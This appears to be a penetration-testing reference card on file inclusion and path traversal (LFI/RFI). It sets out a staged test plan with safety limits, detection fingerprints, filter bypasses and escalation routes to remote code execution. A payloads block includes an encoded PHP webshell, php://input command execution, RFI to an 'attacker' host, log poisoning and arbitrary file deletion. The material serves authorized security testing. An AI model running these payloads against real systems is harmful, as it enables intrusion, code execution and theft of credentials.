# File Inclusion and Path Traversal (LFI/RFI)

`pentesting-web/file-inclusion/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/README.md)

> User input controlling a server-side file path lets an attacker read local files, traverse directories, or include/execute remote or poisoned content, frequently escalating LFI to RCE.

## Fire when you see (fingerprints)
- URL/body params naming a file or view: ?page= ?file= ?path= ?include= ?inc= ?doc= ?template= ?lang= ?cat= ?dir= ?view= ?content= (top-25 list in page)
- PHP stacks using include/require/include_once/require_once on user input
- Responses reflecting file contents or erroring on bad paths; directory listing returned when asking for a directory (Java)
- Exposed /.git/HEAD or /.git/config (source disclosure)
- HTML-to-PDF generators (TCPDF Producer field, html2pdf/Html2Pdf::writeHTML) processing user HTML/SVG
- PHPSESSID cookie (session-file inclusion), presence of phpinfo, pearcmd.php in PHP docker images
- Download/log-viewer endpoints concatenating a filename (e.g. get_system_log?log_identifier=)
- Go apps using path.Clean on filesystem names; Python os.path.join with user input


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* input influences a file path · *do:* confirm a param names a file/view (`?page= ?file= ?path= ?include= ?template= ?lang= ?doc=` — card top-25) or a download/log endpoint concatenating a filename (`get_system_log?log_identifier=`); note stack (PHP include/require, Java dir-listing, Go path.Clean, Python os.path.join) · *expect:* a path-controlling param · *→* pass: P1 · fail: no such input, stop.
- [P0.2] controlled in-scope target; proxy on; `curl --path-as-is` to preserve traversal; baseline the param with a known-good value. Operator fires. floor: read system files to prove; if a read returns third-party secrets/PII, capture ONE redacted line and STOP.

**P1 · Surface mapping**
- [P1.1] enumerate every param/endpoint mapping input→filesystem path (page/template includers, doc/report fetchers, log viewers, download handlers) — one line per sink.
- [P1.2] classify the engine per sink: PHP (wrappers available), Java (dir listing), Go (`path.Clean` ignores `\`/drive → `safe\..\..\Windows\win.ini` survives), Python (`os.path.join` drops prior components on absolute) — dictates the bypass set.
- [P1.3] probe source-disclosure freebies: `/.git/HEAD` + `/.git/config` (if present, `git-dumper` then `git checkout .`); note phpinfo, `pearcmd.php`, PHPSESSID.

**P2 · Detection probes**
- [P2.1] *do:* inject `../../../etc/passwd` (and `..\..\Windows\win.ini` / `C:\Windows\win.ini`, `/`↔`\` swaps) · *expect:* body contains `root:x:0:0:` (or win.ini `[fonts]`/`[extensions]`) = traversal read · *→* pass: P3 · fail: P2.2.
- [P2.2] *trigger:* PHP sink · *do:* `php://filter/convert.base64-encode/resource=<file>` on the page itself · *expect:* a base64 blob that decodes to source with no execution = LFI + wrapper support · *→* pass: P3 · fail: P2.3.
- [P2.3] *trigger:* no output returned (blind) · *do:* php-filter error-based oracle (UCS-4LE size-bomb + `dechunk` + iconv shifts; synacktiv `php_filter_chains_oracle_exploit`) · *expect:* differential error/latency per probed byte = boolean char-by-char read · floor: the size-bomb is memory-heavy — low iteration count on a controlled target, do NOT loop at scale (worker OOM = DoS). *→* pass: P3 · fail: class not present, stop.

**P3 · Confirmation**
- [P3.1] *do:* baseline (`?page=<legit>` → normal 200) vs one-changed-variable (`?page=../../../etc/passwd`); then map depth — fetch `/etc/passwd`, then `private/../../../etc/passwd` from an existing folder · *expect:* only the traversal value yields file content, consistently across depth = deterministic LFI (not a false positive) · *→* pass: P4.

**P4 · Exploitation ladder (read → exec)**
- [P4.1] *do:* read one sensitive app file (config with DB creds / framework secret) · *expect:* secret present · floor: ONE redacted proof line, STOP — no harvesting, no third-party PII beyond one record.
- [P4.2] *trigger:* wrapper/RFI support from P2.2 · *do:* RFI `?page=http://attacker/mal.php` (if `allow_url_include=On`), or `data://text/plain;base64,<benign>` / `php://input` raw `<?php echo … ?>`, or `expect://id` — whichever the probe showed supported (see Payloads) · *expect:* benign marker/command runs = LFI/RFI→RCE · floor: benign code only, hosted on your own box.
- [P4.3] *trigger:* readable log/proc · *do:* log poisoning — inject PHP in `User-Agent`/`Authorization`, then include `/var/log/apache2/access.log` or `/proc/self/environ` · *expect:* payload executes on include = RCE · floor: benign command; record the poisoned entry for cleanup.
- [P4.4] *trigger:* php-filter read only, no writable file · *do:* iconv filter chain to synthesize PHP, or CVE-2024-2961 (glibc iconv 3-byte overflow) to turn the filter read into code exec · *expect:* exec with no file dropped = pure-read→RCE · floor: benign, controlled target only.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* a write primitive (JMF/XML listener, ZIP extractor, or upload+include) · *do:* drop a benign webshell under webroot via traversal, then include/execute it · *expect:* RCE · ref Related `file-upload/README.md` (upload then include; `zip://`, `phar://`), `phar-deserialization.md`. floor: your own filename, remove after proof.
- [P5.2] *trigger:* access-log readable · *do:* harvest a GET-based auth token (`AuthenticationToken`/`token`/`sid`) from the log — your OWN session only — and replay · *expect:* auth-bypass pivot · floor: your own token only.
- [P5.3] *trigger:* delete primitive (unlink via traversal) · *do:* prove by deleting a file YOU uploaded via `../` · *expect:* your file gone = write/delete confirmed · floor: NEVER delete config/lock/`.htaccess`/`index.php` on a live target — the reinstall→admin-RCE and DoS paths are reference-only.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline req/resp, traversal req/resp, the one changed path variable, decoded wrapper output (base64), before/after for any write, OOB log for RCE, screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (file-read vs RCE vs RCE-chain) — do not claim RCE from a read-only proof.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "non-recursive strip filtered `../`, `....//` bypassed — confirmed"; "`allow_url_include` Off — RFI blocked") + evidence ref to this card's `## Live results` and engagement memory. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** baseline (`?page=<legit>` → normal 200) vs one-changed-variable (`?page=../../../etc/passwd`), replayed clean: ONLY the traversal value returns the target file's verbatim content — `root:x:0:0:` from `/etc/passwd` (or `win.ini` `[fonts]`/`[extensions]`) — and the read stays **consistent as depth varies** (`/etc/passwd` vs `private/../../../etc/passwd` from an existing folder), which separates a real traversal from a reflecting FP. Blind variant: the php-filter error-based oracle's per-byte differential (bomb-triggered error vs none). LFI→RCE rungs escalate the signal to a unique-token OOB callback or benign per-OS output (`uid=`/`gid=`) fired only by the poisoned/included payload.
- **Success shapes:** read — `/etc/passwd` → `root:x:0:0:`, Windows `win.ini` → `[fonts]`/`[extensions]` (`/`↔`\` swap; Go `path.Clean` lets `safe\..\..\Windows\win.ini` survive; Python `os.path.join` absolute-path reset); wrapper read — `php://filter/convert.base64-encode/...` → base64 decoding to source with no execution, `php://fd/<n>`; blind — UCS-4LE+`dechunk`+iconv error oracle char-by-char. RCE — RFI `http://`/`\\UNC` (`allow_url_include=On`), `data://`/`php://input` raw PHP, `expect://id`, `zip://`/`phar://`, log / `/proc/self/environ` poisoning, iconv filter-chain / CVE-2024-2961 (pure-read→RCE) → `uid=`/OAST. A missing shape (a Windows read, a blind-only sink) is not a negative.
- **Benign proof (floor):** prove on a NON-sensitive file (`/etc/passwd`/`win.ini` or an operator sentinel); if a read returns third-party secrets/PII capture ONE redacted line then STOP — no harvesting; RCE rung = benign read-only cmd / OOB token, code hosted on your own box, poisoned log entry recorded for cleanup; run the size-bomb oracle at LOW iteration (worker OOM = DoS); NEVER delete config/lock/`.htaccess`/`index.php` — the reinstall→admin-RCE / DoS paths are reference-only.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — LFI/RFI→RCE actually demonstrated (OOB / per-OS output); High — read of a sensitive app secret/config (one record); Medium/Low — read of a non-sensitive file / traversal primitive with no reachable sink. Score the rung PROVEN — never claim RCE from a read-only proof; wrapper availability / `allow_url_include` / a writable-poisonable sink recorded as precondition.
- **Fallback:** clean deterministic oracle (verbatim sentinel read, consistent across depth; OOB / per-OS output for the RCE rung).

**Dedup:** per-input · key = each param/endpoint mapping input→filesystem path (host + route-template + the path param); the write/delete primitives on that same sink are tracked as their own rungs (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject ../../../etc/passwd (Linux) or ..\..\Windows\win.ini / C:\Windows\win.ini / boot.ini (Windows); try / <-> \ swaps
- Determine directory depth by fetching /etc/passwd, then probe folders (private/../../../etc/passwd) to map filesystem
- php://filter/convert.base64-encode/resource=<file> to read source without execution
- Check /.git/HEAD and /.git/config; dump with git-dumper then git checkout .
- Fuzz with Auto_Wordlists file_inclusion_linux.txt/windows.txt, SecLists Fuzzing/LFI, dirTraversal-nix/win.txt
- curl --path-as-is (and --ignore-content-length for /proc) to preserve traversal client-side
- Wrapper probing: data://, php://input, expect://, zip://, phar:// to test protocol support


## Exploitation
- Basic traversal: ?page=../../../etc/passwd ; from-existing-folder utils/scripts/../../../../etc/passwd
- Null byte (%00) to truncate appended suffix (pre-PHP 5.4); path truncation with trailing /././. or ..../ to neutralize appended .php (pre-PHP 5.3)
- Filter-bypass: non-recursive strip ....//....// ; encoding ..%252f.. , ..%c0%af.. , %2e%2e%2f ; prefix /%5C../
- RFI (allow_url_include=On): ?page=http://attacker/mal.php or \\attacker\share\mal.php
- php://filter chains (string.rot13/toupper/tolower, convert.base64-encode/decode, convert.iconv.*, zlib.deflate/inflate, dechunk) to read/transform; iconv chains to generate arbitrary PHP (LFI2RCE via php filters, no file needed)
- php filter error-based oracle (UCS-4LE size bomb + dechunk + iconv shifts) for blind/no-output file read
- data:// and php://input to inject raw PHP; expect://id for command exec; zip://shell.jpg%23payload.php and phar:// (phar deserialization / __HALT_COMPILER stub)
- LFI via assert(): payloads ' and die(highlight_file('/etc/passwd')) or ' / ' and die(system("id")) or '
- HTML-to-PDF SVG/IMG traversal (TCPDF <=6.8.2): xlink:href/img src with ..%2f or %252f decoded after filter -> read local files rendered into PDF
- CVE-2024-2961 (glibc iconv 3-byte overflow) turns any php-filter file read into RCE
- Arbitrary file write via traversal (JMF/XML listener, ZIP extractor) dropping webshell under webroot; arbitrary file DELETE via traversal (unlink) incl. second-order stored paths


## Escalation
- LFI -> RCE via log poisoning: inject PHP in User-Agent / Authorization Basic / GET param, include /var/log/apache2/access.log or nginx access.log
- LFI -> RCE via /proc/self/environ (User-Agent payload), /proc/$PID/fd/$FD brute, /var/mail/<user> or /var/spool/mail/<user> (SMTP), vsftpd.log, PHP session files /var/lib/php5/sess_<PHPSESSID>
- LFI -> RCE via uploaded file (payload in image metadata/zip), phpinfo() temp-file race, Nginx temp files, PHP_SESSION_UPLOAD_PROGRESS, segmentation-fault temp-file retention, eternal-waiting brute force
- LFI -> RCE via pearcmd.php + URL args (config-create to write /tmp/hello.php), Orange Tsai confusion-attack CRLF chain
- Read access logs to harvest GET-based auth tokens (AuthenticationToken/token/sid) and replay -> auth bypass
- Arbitrary file DELETE -> re-run installer (delete wp-config.php / install.lock) with attacker admin -> RCE; delete .htaccess/index.php to remove protections; delete plugin main file to drop capability checks -> privesc; DoS
- RFI remote inclusion / file poisoning -> direct code execution


## Bypasses
- Null byte %00; path truncation (trailing dots/slashes); double URL-encoding %252f; overlong UTF-8 %c0%af
- Non-recursive strip bypass ....//....//
- / to \ swap; leading fake dir a/../; maintain initial path /var/www/../../etc/passwd; wrapper case-insensitivity PhP://filter
- base64 php-filter extension-check bypass (append .php after base64 that decodes to junk)
- Go path.Clean does not understand Windows backslashes/drive letters -> safe\..\..\Windows\win.ini survives; Python os.path.join drops prior components on absolute path


## Payloads
```
http://t/index.php?page=../../../etc/passwd%00
php://filter/convert.base64-encode/resource=file:///etc/passwd
php://filter/convert.iconv.utf-8.utf-16le|... (iconv chain) ; php://filter/zlib.deflate/convert.base64-encode/resource=file:///etc/passwd
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+
PHP://filter/convert.base64-decode/resource=data://plain/text,<b64>.php
zip://shell.jpg%23payload.php ; rar://shell.jpg%23payload.php
expect://id ; curl -XPOST 't/index.php?page=php://input' --data '<?php system("id"); ?>'
GET /index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=phpinfo()?>+/tmp/hello.php
curl --path-as-is 'http://t/get_system_log?log_identifier=../../../../proc/self/environ' --ignore-content-length
POST remove action: key=/uploads/../data/install.lock (arbitrary delete -> reinstall)
```


## Tools
- fimap
- git-dumper (uv tool install git-dumper)
- wfuzz
- synacktiv php_filter_chains_oracle_exploit
- Auto_Wordlists file_inclusion_linux/windows.txt, SecLists Fuzzing/LFI
- PayloadsAllTheThings File Inclusion


## Notes
- Null-byte solved since PHP 5.4; path truncation corrected PHP 5.3; allow_url_include Off by default
- php-filter functions vulnerable to blind read oracle: file_get_contents, readfile, finfo->file, getimagesize, md5_file, sha1_file, hash_file, file, parse_ini_file, copy, file_put_contents, stream_get_contents, fgets, fread, fgetc, fgetcsv, fpassthru, fputs
- Config-time vs upload-time path validation gap (AhsayCBS): saved root checked but per-upload client dir fields not re-checked
- Delete primitive only proven by deleting your own file via ../; do not delete config/lock/.htaccess on live targets


## Diagrams to review (not in text)
- `../../images/image (1031).png` — Figure near 'To Fatal Error' section; likely a screenshot of the PHP fatal error produced by including /usr/bin/phar twice. Prose does not detail what the error page shows, so open to see the exact error output/behaviour
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1031).png


## Related
- pentesting-web/file-upload/README.md (upload payload then include it; zip/phar)
- deserialization/phar-deserialization.md
- lfi2rce-via-php-filters.md
- lfi2rce-via-nginx-temp-files.md
- lfi2rce-via-phpinfo.md
- lfi2rce-via-temp-file-uploads.md (Windows + segfault)
- via-php_session_upload_progress.md
- network-services-pentesting: jira (Atlassian :: traversal), wordpress, adobe-coldfusion
- command-injection



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- LFI2RCE via compress.zlib + PHP_STREAM_PREFER_STUDIO + Path Disclosure race: RAW has a dedicated technique for when the server checks for PHP marks in the temp file but you can exfiltrate its path; the card's escalation list enumerates the other temp-file races (phpinfo, Nginx, SESSION_UPLOAD_PROGRESS, segfault, eternal-waiting) but omits this one entirely.
- php://fd (and php://stdin/stdout/stderr) wrapper: RAW documents reading open file descriptors via php://fd/<n> to exfiltrate already-opened file contents; card's wrapper list (data/input/expect/zip/phar) does not include php://fd at all.
